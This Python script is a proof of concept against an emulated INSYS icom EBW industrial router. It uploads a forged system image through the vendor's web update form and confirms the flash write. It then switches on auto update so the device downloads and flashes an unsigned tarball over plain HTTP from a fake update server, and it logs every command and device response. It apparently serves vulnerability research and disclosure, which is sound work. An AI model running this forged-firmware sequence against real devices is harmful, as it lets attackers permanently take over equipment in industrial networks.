#!/usr/bin/env python3
"""PoC sequence against the emulated INSYS icom EBW 2.12.22 (needs emu_lab.py running).

usage: python3 -I poc_run.py <ctl.sock> <console.log> <forged image> <transcript file> [password]

  A. unauthenticated GET /                       -> 401 (vendor thttpd basic auth, as shipped)
  B. web update form: upload forged system image -> device only shows its MD5
  C. confirm (cgi_c_write_image type=k)          -> forged image written to /dev/mtd_initramfs
  D. auto update: device fetches 46.system.tar.gz over plain HTTP from the (fake) update
     server, checks it against the .md5 shipped in the same tarball, flashes it, reboots
  E. after the reboot the system partition still contains the forged image
Every command and its real output is appended to the transcript file.
"""
import hashlib
import json
import os
import socket
import sys
import time


class Lab:
    def __init__(self, sock, password):
        self.sock, self.password = sock, password
        self.n = 0
        self.transcript = None

    def log(self, text):
        if self.transcript:
            self.transcript.write(text.rstrip("\n") + "\n")
            self.transcript.flush()

    def ctl(self, req):
        c = socket.socket(socket.AF_UNIX)
        c.settimeout(400)
        c.connect(self.sock)
        c.sendall(json.dumps(req).encode("utf-8") + b"\n")
        data = b""
        while not data.endswith(b"\n"):
            chunk = c.recv(1 << 20)
            if not chunk:
                break
            data += chunk
        return json.loads(data.decode("utf-8", "replace"))

    def step(self, title):
        line = f"\n===== {time.strftime('%Y-%m-%d %H:%M:%S')} {title}"
        print(line)
        self.log(line)

    def sh(self, cmd, wait=60, tries=4):
        self.log(f"\n[guest shell]# {cmd}")
        for i in range(tries):
            r = self.ctl({"op": "sh", "cmd": cmd, "wait": wait})
            if r.get("out") and not r.get("timeout"):
                out = r["out"]
                # strip the echoed command and the RC marker line
                lines = out.split("\n")
                keep = [l for l in lines if "__RC" not in l and not cmd.split(";")[0][:20] in l]
                res = "\n".join(keep).strip("\n")
                self.log(res)
                return res
            time.sleep(2)
        self.log("(no output)")
        return ""

    def http(self, method, path, auth=False, headers=None, body=None, body_file=None, max_=400000, timeout=240):
        self.n += 1
        req = {"op": "http", "method": method, "path": path, "auth": auth, "headers": headers or {},
               "body": body, "body_file": body_file, "max": max_, "timeout": timeout}
        shown = {k: v for k, v in req.items() if k not in ("max", "timeout")}
        if body_file:
            shown["body_file"] = os.path.basename(body_file)
        self.log(f"\n[host -> device] {json.dumps(shown)}")
        r = self.ctl(req)
        self.log(f"[device -> host] HTTP {r.get('status')} {r.get('reason')}  ({r.get('bytes')} bytes)")
        b = r.get("body", "")
        main = b.split('<div class="main">', 1)[-1] if '<div class="main">' in b else b
        main = main.split('<div class="help">', 1)[0]
        self.log("HTTP response body (main pane, raw HTML):\n" + main.strip())
        if "error" in r:
            self.log("ERROR " + str(r))
        return r


def wait_http(lab, expect=401, timeout=300):
    t0 = time.time()
    while time.time() - t0 < timeout:
        try:
            r = lab.ctl({"op": "http", "method": "GET", "path": "/", "max": 3000})
            if r.get("status") == expect:
                return r
        except Exception:
            pass
        time.sleep(5)
    raise SystemExit("device web server did not come up")


def main():
    sock, console, forged, transcript = sys.argv[1:5]
    password = sys.argv[5] if len(sys.argv) > 5 else "labpass"
    img = open(forged, "rb").read()
    md5 = hashlib.md5(img).hexdigest()
    size = len(img)
    lab = Lab(sock, password)
    lab.transcript = open(transcript, "w", encoding="utf-8")
    lab.log(f"PoC transcript {time.strftime('%Y-%m-%d %H:%M:%S')}; forged image {os.path.basename(forged)}: "
            f"{size} bytes, md5 {md5}")

    lab.step("A. device booted (vendor user space from the original initramfs), unauthenticated GET /")
    wait_http(lab)
    lab.http("GET", "/")
    lab.sh("cat /proc/version; cat /proc/sys/kernel/hostname; ps | grep -E 'thttpd|busybox' | grep -v grep | head -4",
           wait=60)

    lab.step("B.0 state of the system flash partition BEFORE the attack (/dev/mtd_initramfs -> /dev/mtd13)")
    lab.sh("ls -l /dev/mtd_initramfs; head -c %d /dev/mtd_initramfs | md5sum; hexdump -C -n 64 /dev/mtd_initramfs" % size)
    lab.sh("cat /etc/auto_update 2>&1 | head -3")

    lab.step("B.1 upload the forged system image through the vendor update form (authenticated session, "
             "multipart field 'update')")
    r = lab.http("POST", "/cgi_c_update", auth=True,
                 headers={"Content-Type": "multipart/form-data; boundary=----B0607pocboundary"},
                 body_file=os.path.join(os.path.dirname(sock), "upload_body.bin"))
    ok_b = (md5 in r.get("body", "")) and ("cgi_c_write_image" in r.get("body", ""))
    lab.log(f"[check] device echoes the attacker image's MD5 and offers the write form: {ok_b}")
    lab.sh("ls -la /tmp/update; cat /tmp/update/image.md5; md5sum /tmp/update/image")

    lab.step("C. confirm the write: POST cgi_c_write_image type=k (the form's only input)")
    r = lab.http("POST", "/cgi_c_write_image", auth=True,
                 headers={"Content-Type": "application/x-www-form-urlencoded"}, body="type=k")
    for _ in range(12):
        out = lab.sh("pidof write_flash", wait=20)
        if out.strip() == "":
            break
    time.sleep(5)
    lab.step("C.2 read back the system partition AFTER the web update")
    after = lab.sh("head -c %d /dev/mtd_initramfs | md5sum; md5sum /dev/mtd_initramfs; hexdump -C -n 64 /dev/mtd_initramfs" % size)
    lab.log(f"[check] flash MD5 equals the forged image MD5 ({md5}): {md5 in after}")

    lab.step("D. auto update: enable it through the vendor form and press 'search for updates now' "
             "(update server = 192.168.1.2:8000, plain HTTP)")
    lab.http("POST", "/cgi_c_update", auth=True,
             headers={"Content-Type": "multipart/form-data; boundary=----B0607pocboundary"},
             body_file=os.path.join(os.path.dirname(sock), "autoupdate_body.bin"))
    lab.sh("cat /etc/auto_update")
    log = ""
    for _ in range(14):
        time.sleep(10)
        log = lab.sh("cat /var/log/auto_update", wait=40)
        if "Finished auto update" in log:
            break
    lab.log(f"[check] vendor log reports the HTTP download and a successful system update: "
            f"{'Downloaded' in log and 'new system image installed' in log}")

    lab.step("E. the device reboots itself after a successful auto update - wait for it")
    t0 = time.time()
    while time.time() - t0 < 240:
        try:
            n = open(console, "rb").read().count(b"Booting Linux")
        except OSError:
            n = 0
        if n >= 2:
            break
        time.sleep(5)
    lab.log(f"[check] guest kernel boots observed in console.log: {n}")
    wait_http(lab)
    lab.sh("uptime; cat /etc/auto_update | head -2", wait=90)
    lab.step("E.2 system partition after the reboot")
    lab.sh("head -c %d /dev/mtd_initramfs | md5sum; hexdump -C -n 64 /dev/mtd_initramfs" % size, wait=90)
    lab.step("F. fake update server request log")
    srv = lab.ctl({"op": "log", "n": 200})
    lab.log(srv.get("log", ""))
    lab.log("\n===== done")
    print("DONE")


if __name__ == "__main__":
    main()
